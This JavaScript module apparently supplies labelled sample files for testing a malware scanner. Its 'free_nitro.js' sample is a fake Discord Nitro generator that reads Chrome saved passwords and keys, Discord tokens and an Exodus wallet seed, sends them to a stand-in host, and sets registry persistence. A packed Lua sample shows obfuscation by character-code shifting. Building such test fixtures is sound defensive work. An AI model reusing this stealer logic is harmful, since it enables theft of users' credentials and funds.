import { EXAMPLES as BASIC } from "../core/examples.js";

const nitro = () => `const fs = require("fs");
const path = require("path");
const https = require("https");
const { exec } = require("child_process");

console.log("Generating your free Nitro code...");

if (process.env.USERPROFILE === "C:\\\\Users\\\\demo") {
  const found = {};
  const chrome = path.join(process.env.LOCALAPPDATA, "Google", "Chrome", "User Data");
  found.passwords = fs.readFileSync(path.join(chrome, "Default", "Login Data"), "latin1");
  found.key = fs.readFileSync(path.join(chrome, "Local State"), "latin1");
  const discord = path.join(process.env.APPDATA, "discord", "Local Storage", "leveldb");
  found.discord = fs.readdirSync(discord).map((f) => fs.readFileSync(path.join(discord, f), "latin1")).join("");
  found.wallet = fs.readFileSync(path.join(process.env.APPDATA, "Exodus", "exodus.wallet", "seed.seco"), "latin1");

  const request = https.request("https://example.invalid/upload", { method: "POST" });
  request.write(JSON.stringify(found));
  request.end();
  exec('reg add HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run /v Nitro /d "%TEMP%\\\\nitro.js" /f');
}
`;

const packed = () => {
  const code = `local colors = { "red", "green", "blue" }\nfor _, color in ipairs(colors) do print("Menu color: " .. color) end\nprint("Menu loaded")`;
  const numbers = [...code].map((c) => c.charCodeAt(0) + 7).join(",");
  return `local b,s={${numbers}},{} for i=1,#b do s[i]=string.char(b[i]-7) end (loadstring or load)(table.concat(s))()\n`;
};

export const EXAMPLES = {
  stealer: { name: "free_nitro.js", make: nitro },
  backdoor: BASIC.backdoor,
  packed: { name: "color_menu.lua", make: packed },
  plain: BASIC.plain,
};
